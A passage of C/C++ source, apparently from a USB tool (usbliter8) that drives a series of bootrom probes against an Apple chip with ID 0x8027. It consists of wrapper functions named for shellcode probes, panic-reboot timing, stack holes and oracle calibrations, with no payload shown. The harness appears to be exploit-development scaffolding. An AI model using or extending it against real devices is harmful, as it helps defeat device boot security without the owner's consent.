int usbliter8RunT8027Ops3PostserviceRombaseDctlCalibration(
        UsbLiter8Device &device) {
    (void)device;
    return -7;
}

int usbliter8RunT8027Ops3RombaseDirectDctlCalibration(
        UsbLiter8Device &device) {
    (void)device;
    return -7;
}

int usbliter8RunT8027UsbSuspWorkerServiceCalibration(
        UsbLiter8Device &device) {
    (void)device;
    return -7;
}

int usbliter8RunT8027Ops3EarlyState6ScrubCalibration(
        UsbLiter8Device &device) {
    (void)device;
    return -7;
}

int usbliter8RunT8027Ops3AbortLifecycleV2Probe(
        UsbLiter8Device &device) {
    (void)device;
    return -7;
}

int usbliter8RunT8027Ops3ForeignFillerCalibration(
        UsbLiter8Device &device) {
    (void)device;
    return -7;
}

int usbliter8RunT8027DartUnit7DefaultPanicProbe(
        UsbLiter8Device &device, bool control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_dart_unit7_default_panic_probe(control);
}

int usbliter8RunT8027DartState4Probe(
        UsbLiter8Device &device, bool control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_dart_state4_probe(control);
}

int usbliter8RunT8027DartUnit7RomReconnectProbe(
        UsbLiter8Device &device, bool control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_dart_unit7_rom_reconnect_probe(control);
}

int usbliter8RunT8027DartUnit7Ops8DirectShellcodeProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_dart_unit7_ops8_direct_shellcode_probe(return_control);
}

int usbliter8RunT8027DartUnit7Ops8PreResetDiagnostic(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_dart_unit7_ops8_prereset_diag();
}

int usbliter8RunT8027DartUnit7Ops8SeededPreResetDiagnostic(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_dart_unit7_ops8_seeded_prereset_diag();
}

int usbliter8RunT8027DartUnit7Ops8PhasePreResetDiagnostic(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_dart_unit7_ops8_phase_prereset_diag();
}

int usbliter8RunT8027DartUnit7Ops8DualSlotPreResetDiagnostic(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_dart_unit7_ops8_dual_slot_prereset_diag();
}

int usbliter8RunT8027DartUnit7Ops8CacheColdDiagnostic(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_dart_unit7_ops8_cache_cold_diag();
}

int usbliter8RunT8027DartUnit7Ops8RomShutdownDiagnostic(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_dart_unit7_ops8_rom_shutdown_diag();
}

int usbliter8RunT8027Ops8TerminalRomShutdownDiagnostic(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops8_terminal_rom_shutdown_diag();
}

int usbliter8RunT8027Ops8TerminalSuspendWakeRomShutdownDiagnostic(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops8_terminal_suspend_wake_rom_shutdown_diag();
}

int usbliter8RunT8027Ops8TerminalDirectDctlDiagnostic(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops8_terminal_direct_dctl_diag();
}

int usbliter8RunT8027Ops8TerminalDirectDctlSuspendWakeDiagnostic(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops8_terminal_direct_dctl_suspend_wake_diag();
}

int usbliter8RunT8027Ops8PendingClearingSelftriggerDiagnostic(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops8_pending_clearing_selftrigger_diag();
}

int usbliter8RunT8027Ops8PendingQuietSelftriggerDiagnostic(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops8_pending_quiet_selftrigger_diag();
}

int usbliter8RunT8027Ops8PendingStatusConsumerDiagnostic(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops8_pending_status_consumer_diag();
}

int usbliter8RunT8027Ops8PendingRomStatusConsumerDiagnostic(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops8_pending_rom_status_consumer_diag();
}

int usbliter8RunT8027Ops8RomSnakStatusConsumerPair(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops8_rom_snak_status_consumer_pair(return_control);
}

int usbliter8RunT8027Ops8RomSnakAck0OffsetPair(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops8_rom_snak_ack0_offset_pair(return_control);
}

int usbliter8RunT8027Ops7CachelineShutdownPair(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops7_cacheline_shutdown_pair(return_control);
}

int usbliter8RunT8027Ops7CachelineShutdownPollPair(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops7_cacheline_shutdown_poll_pair(return_control);
}

int usbliter8RunT8027Ops8ResetCivacSelftriggerPair(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops8_reset_civac_selftrigger_pair(return_control);
}

int usbliter8RunT8027Ops8ResetCivacAck0PhasePair(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops8_reset_civac_ack0_phase_pair(return_control);
}

int usbliter8RunT8027Ops8ResetCivacCalibratedSlotPair(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops8_reset_civac_calibrated_slot_pair(return_control);
}

int usbliter8RunT8027Ops8ResetCivacConsumerPair(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops8_reset_civac_consumer_pair(return_control);
}

int usbliter8RunT8027Ops8ResetCivacPretriggerConsumer(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops8_reset_civac_pretrigger_consumer();
}

int usbliter8RunT8027Ops8ResetCivacSplitPointerConsumer(
    UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops8_reset_civac_split_pointer_consumer();
}

int usbliter8RunT8027Ops8ResetCivacQuietConsumer(
    UsbLiter8Device &device, uint32_t quiet_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops8_reset_civac_quiet_consumer(quiet_us);
}

int usbliter8RunT8027Ops8ResetCivacPredrainConsumer(
    UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops8_reset_civac_predrain_consumer();
}

int usbliter8RunT8027Ops8SourcePointerReadback(UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops8_source_pointer_readback();
}

int usbliter8RunT8027Ops8SourceRequestProvenancePair(
    UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops8_source_request_provenance_pair(return_control);
}

int usbliter8RunT8027Ops8SourcePrefixProvenancePair(
    UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops8_source_prefix_provenance_pair(return_control);
}

int usbliter8RunT8027Ops8StatusCalibration(UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops8_status_calibration();
}

int usbliter8RunT8027Ops8StatusBurstCalibration(UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_ops8_status_burst_calibration();
}

int usbliter8RunT8027PostFcallDirectEntryMultiholePulseProbe(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_post_fcall_direct_entry_multihole_pulse_probe();
}

int usbliter8RunT8027OriginalDartFullAbortFreshTimerOracleProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_original_dart_full_abort_fresh_timer_oracle_probe(
        return_control);
}

int usbliter8RunT8027OriginalDartStatusEdgeFreshTimerOracleProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_original_dart_status_edge_fresh_timer_oracle_probe(
        return_control);
}

int usbliter8RunT8027OriginalDartStatusEdgeDirectPulseOracleProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_original_dart_status_edge_direct_pulse_oracle_probe(
        return_control);
}

int usbliter8RunT8027OriginalDartPreabortUnmaskDirectPulseOracleProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_original_dart_preabort_unmask_direct_pulse_oracle_probe(
        return_control);
}

int usbliter8RunT8027OriginalPredartUnmaskDirectPulseOracleProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_original_predart_unmask_direct_pulse_oracle_probe(
        return_control);
}

int usbliter8RunT8027NativeWd1DoubleGetstatusCalibration(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_wd1_double_getstatus_calibration();
}

int usbliter8RunT8027DirectPanicIrqContinuityProbe(
        UsbLiter8Device &device, uint32_t panic_counter) {
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_direct_panic_irq_continuity_probe(panic_counter);
}

int usbliter8RunT8027DirectPanicIrqPulseProbe(
        UsbLiter8Device &device, uint32_t panic_counter) {
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_direct_panic_irq_pulse_probe(panic_counter);
}

int usbliter8RunT8027DirectPanicFiqTimerProbe(
        UsbLiter8Device &device, uint32_t panic_counter) {
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_direct_panic_fiq_timer_probe(panic_counter);
}

int usbliter8RunT8027ActiveFaultframeDctlProbe(
        UsbLiter8Device &device, bool dctl_target) {
    if (!t8027_faultframe_hardware_enabled()) return -30;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_active_faultframe_dctl_probe(dctl_target);
}

int usbliter8RunT8027NativeWd1LongIdleCalibration(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_wd1_long_idle_calibration();
}

int usbliter8RunT8027NativeWd1DoubleGetstatus20sCalibration(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_wd1_double_getstatus_20s_calibration();
}

int usbliter8RunT8027NativeWd1AbortClearlenCalibration(
        UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_wd1_abort_clearlen_calibration();
}

int usbliter8RunT8027UsbTaskDepthStateOracle(
        UsbLiter8Device &device, uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_probe_usb_task_depth_state_oracle(critical_depth);
}

int usbliter8RunT8027UsbTaskDepthSettleOracle(
        UsbLiter8Device &device, uint32_t critical_depth,
        uint32_t prewrite_settle_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_probe_usb_task_depth_settle_oracle(
        critical_depth, prewrite_settle_us);
}

int usbliter8RunT8027UsbTaskUpperDepthSettleOracle(
        UsbLiter8Device &device, uint32_t critical_depth,
        uint32_t prewrite_settle_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_probe_usb_task_upper_depth_settle_oracle(
        critical_depth, prewrite_settle_us);
}

int usbliter8RunT8027UsbTaskDepthConsumerOracle(void) {
    if (!initialized) return -1;
    return t8027_usb_task_depth_consumer_oracle();
}

int usbliter8RunT8027UsbTaskDepthIdentifyConsumerOracle(void) {
    if (!initialized) return -1;
    return t8027_usb_task_depth_identify_consumer_oracle();
}

int usbliter8RunT8027UsbTaskDepthIdentifyConsumerRecoveryOracle(
        uint32_t reset_recovery_ms) {
    if (!initialized) return -1;
    return t8027_usb_task_depth_identify_consumer_recovery_oracle(
        reset_recovery_ms);
}

int usbliter8RunT8027IdentifyRetryWithoutResetOracle(
        uint32_t reset_recovery_ms) {
    if (!initialized) return -1;
    return t8027_identify_retry_without_reset_oracle(reset_recovery_ms);
}

int usbliter8RunT8027IdentifyTwiceNoResetOracle(void) {
    if (!initialized) return -1;
    return t8027_identify_twice_no_reset_oracle();
}

int usbliter8RunT8027DirectPanicCounterSettleOracle(void) {
    if (!initialized) return -1;
    return t8027_direct_panic_counter_settle_oracle();
}

int usbliter8RunT8027DirectPanicCounterZlpSettleOracle(void) {
    if (!initialized) return -1;
    return t8027_direct_panic_counter_zlp_settle_oracle();
}

int usbliter8RunT8027DirectPanicCounterPrefixSettleOracle(void) {
    if (!initialized) return -1;
    return t8027_direct_panic_counter_prefix_settle_oracle();
}

int usbliter8RunT8027UsbTaskDepthResetStateOracle(
        UsbLiter8Device &device, uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_probe_usb_task_depth_reset_state_oracle(critical_depth);
}

int usbliter8RunT8027UsbTaskDepthResetStateStage1(UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_usb_task_depth_reset_state_stage1();
}

int usbliter8RunT8027UsbTaskDepthResetStateStage2(
        UsbLiter8Device &device, uint32_t critical_depth) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_usb_task_depth_reset_state_stage2(critical_depth);
}

int usbliter8RunT8027UsbTaskDepthBaselineStage2(
        UsbLiter8Device &device, bool write_depth2) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_usb_task_depth_baseline_stage2(write_depth2);
}

int usbliter8RunT8027UsbTaskDepthResetOnlyStage2(UsbLiter8Device &device) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_usb_task_depth_reset_only_stage2();
}

int usbliter8RunT8027DirectPanicCounterLifecycleOracleProbe(
        UsbLiter8Device &device, bool counter_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_direct_panic_counter_lifecycle_oracle_probe(
        counter_control);
}

int usbliter8RunT8027DirectPanicCounterLifecycleOracleRecoveryProbe(
        UsbLiter8Device &device, bool counter_control,
        uint32_t reset_recovery_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_direct_panic_counter_lifecycle_oracle_recovery_probe(
        counter_control, reset_recovery_us);
}

int usbliter8RunT8027DirectPanicCounterLifecycleSemanticAbortProbe(
        UsbLiter8Device &device, bool counter_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_direct_panic_counter_lifecycle_semantic_abort_probe(
        counter_control);
}

int usbliter8RunT8027DirectPanicCounterLifecycleFullAbortProbe(
        UsbLiter8Device &device, bool counter_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_direct_panic_counter_lifecycle_full_abort_probe(
        counter_control);
}

int usbliter8RunT8027DirectPanicCounterLifecycleFullAbortFirst50Probe(
        UsbLiter8Device &device, bool counter_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_direct_panic_counter_lifecycle_full_abort_first50_probe(
            counter_control);
}

int usbliter8RunT8027ResetOnlyOriginalTransactionLr1RetryProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_reset_only_original_transaction_lr1_retry_probe(
        reset_recovery_us);
}

int usbliter8RunT8027ResetOnlyOriginalTransactionLr1InWarmupProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_reset_only_original_transaction_lr1_in_warmup_probe(
        reset_recovery_us);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullTimerCallbackPulseProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_timer_callback_pulse_probe(
            return_control);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullIrqStackHolePulseProbe(
        UsbLiter8Device &device, bool canonical_stream_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_irq_stack_hole_pulse_probe(
            canonical_stream_control);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullIrqFullStackHolePulseProbe(
        UsbLiter8Device &device, bool canonical_stream_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_irq_full_stack_hole_pulse_probe(
            canonical_stream_control);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullDartCleanupSlotPulseProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_dart_cleanup_slot_pulse_probe(
            return_control);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullDartCleanupSlotResetPulseProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_dart_cleanup_slot_reset_pulse_probe(
            return_control);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullDartCleanupSlotSemanticAbortPulseProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_dart_cleanup_slot_semantic_abort_pulse_probe(
            return_control);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullDartCleanupSlotFullAbortDirectPulseProbe(
        UsbLiter8Device &device, bool return_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_dart_cleanup_slot_full_abort_direct_pulse_probe(
            return_control);
}

int usbliter8RunT8027FullLowerCoordinateOriginalTransactionInFillerFullDartCleanupUnmaskProbe(
        UsbLiter8Device &device, bool cleanup_control) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_full_run_lower_coordinate_original_transaction_in_filler_full_dart_cleanup_unmask_probe(
            cleanup_control);
}

int usbliter8RunT8027FullLowerCoordinatePostcontextWakeOneExitProbe(
        UsbLiter8Device &device, uint32_t reset_recovery_us,
        uint32_t lockref_sof_phase_us, uint32_t postcontext_delay_us,
        bool target_depth_zero) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_lower_coordinate_postcontext_wake_one_exit_probe(
        reset_recovery_us, lockref_sof_phase_us, postcontext_delay_us,
        target_depth_zero);
}

int usbliter8RunT8027ShiftNativeLowerCanonicalReset(
        UsbLiter8Device &device, uint32_t observe_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_shift_native_lower_canonical_reset_oracle(observe_us);
}

int usbliter8RunT8027ShiftNativeUpperCanonicalReset(
        UsbLiter8Device &device, uint32_t observe_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_shift_native_upper_canonical_reset_oracle(observe_us);
}

int usbliter8RunT8027ShiftNativeUpperFullContextCanonicalReset(
        UsbLiter8Device &device, uint32_t observe_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_shift_native_upper_full_context_canonical_reset_oracle(
        observe_us);
}

int usbliter8RunT8027ShiftNativeLowerFullContextCanonicalReset(
        UsbLiter8Device &device, uint32_t observe_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_shift_native_lower_full_context_canonical_reset_oracle(
        observe_us);
}

int usbliter8RunT8027ShiftNativeRuntimeFullContextCanonicalReset(
        UsbLiter8Device &device, uint32_t observe_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_shift_native_runtime_full_context_canonical_reset_oracle(
        observe_us);
}

int usbliter8RunT8027ShiftNativeLowerFastNormalized(
        UsbLiter8Device &device, uint32_t abort_sof_phase_us,
        uint32_t observe_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_shift_native_lower_fast_normalized_oracle(
        abort_sof_phase_us, observe_us);
}

int usbliter8RunT8027ShiftNativeLowerEventFastNormalized(
        UsbLiter8Device &device, uint32_t abort_sof_phase_us,
        uint32_t observe_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_shift_native_lower_event_fast_normalized_oracle(
        abort_sof_phase_us, observe_us);
}

int usbliter8RunT8027ShiftNativeLowerEventDeferredFastNormalized(
        UsbLiter8Device &device, uint32_t abort_sof_phase_us,
        uint32_t observe_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_shift_native_lower_event_deferred_fast_normalized_oracle(
        abort_sof_phase_us, observe_us);
}

int usbliter8RunT8027ShiftNativeLowerEventLinkedDeferredFastNormalized(
        UsbLiter8Device &device, uint32_t abort_sof_phase_us,
        uint32_t observe_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return
        t8027_shift_native_lower_event_linked_deferred_fast_normalized_oracle(
            abort_sof_phase_us, observe_us);
}

int usbliter8RunT8027ShiftNativeLowerFast(
        UsbLiter8Device &device, uint32_t abort_sof_phase_us,
        uint32_t observe_us) {
    if (!initialized) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_shift_native_lower_fast_oracle(
        abort_sof_phase_us, observe_us);
}

int usbliter8RunT8027FullShiftSparse(UsbLiter8Device &device,
                                     uint32_t pre_us,
                                     uint32_t lr_gap_us,
                                     bool runqueue_node,
                                     uint32_t critical_depth,
                                     uint32_t abort_sof_phase_us,
                                     bool watchdog_target,
                                     bool irq_census_target,
                                     bool late_enqueue_target) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_full_run_shift_sparse(
        pre_us, lr_gap_us, runqueue_node, critical_depth,
        abort_sof_phase_us, watchdog_target, irq_census_target,
        late_enqueue_target);
}

int usbliter8RunT8027NativePanicRebootShiftSparseRunqueue(
        UsbLiter8Device &device, uint32_t pre_us, int32_t task_shift,
        uint32_t task_state, uint32_t critical_depth, uint32_t lr_gap_us,
        uint32_t abort_sof_phase_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_shift_sparse_runqueue(
        pre_us, task_shift, task_state, critical_depth, lr_gap_us,
        abort_sof_phase_us);
}

int usbliter8RunT8027NativePanicRebootPlus80(UsbLiter8Device &device,
                                             uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_plus80(pre_us);
}

int usbliter8RunT8027NativePanicRebootOriginalSplit(UsbLiter8Device &device,
                                                    uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_original_split(pre_us);
}

int usbliter8RunT8027NativePanicRebootSleep(UsbLiter8Device &device,
                                            uint32_t pre_us,
                                            uint32_t lr_sleep_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_sleep(pre_us, lr_sleep_us);
}

int usbliter8RunT8027NativePanicRebootDepth0(UsbLiter8Device &device,
                                             uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_depth0(pre_us);
}

int usbliter8RunT8027NativePanicRebootDepth0Quiesce(UsbLiter8Device &device,
                                                    uint32_t pre_us,
                                                    uint32_t frames) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_depth0_quiesce(pre_us, frames);
}

int usbliter8RunT8027NativePanicRebootReadyQuiesce(UsbLiter8Device &device,
                                                   uint32_t pre_us,
                                                   uint32_t frames) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_ready_quiesce(pre_us, frames);
}

int usbliter8RunT8027NativePanicRebootEventDepth0(UsbLiter8Device &device,
                                                  uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_event_depth0(pre_us);
}

int usbliter8RunT8027NativePanicRebootWakeWindow(UsbLiter8Device &device,
                                                 uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_wake_window(pre_us);
}

int usbliter8RunT8027NativePanicRebootWakeWindowGic(UsbLiter8Device &device,
                                                    uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_wake_window_gic(pre_us);
}

int usbliter8RunT8027NativePanicRebootWakeGicReady(UsbLiter8Device &device,
                                                   uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_wake_gic_ready(pre_us);
}

int usbliter8RunT8027NativePanicRebootWakeGicReadyLive(UsbLiter8Device &device,
                                                       uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_wake_gic_ready_live(pre_us);
}

int usbliter8RunT8027NativePanicRebootAbortStatus(UsbLiter8Device &device,
                                                  uint32_t pre_us) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_abort_status(pre_us);
}

int usbliter8RunT8027NativePanicRebootLrSplit(UsbLiter8Device &device,
                                              uint32_t pre_us,
                                              uint32_t lr_part1) {
    if (!initialized) return -1;
    if (device.cpid == 0 && identifyOnce(device) != 0) return -1;
    if (device.cpid != 0x8027 || device.pwnd) return -2;
    return t8027_native_panic_reboot_lr_split(pre_us, lr_part1);
}

int usbliter8RunT8027NativePanicRebootLrSafe(UsbLiter8Device &device,
                                             uint32_t pre_us) {
    if (!initialized) return -1;
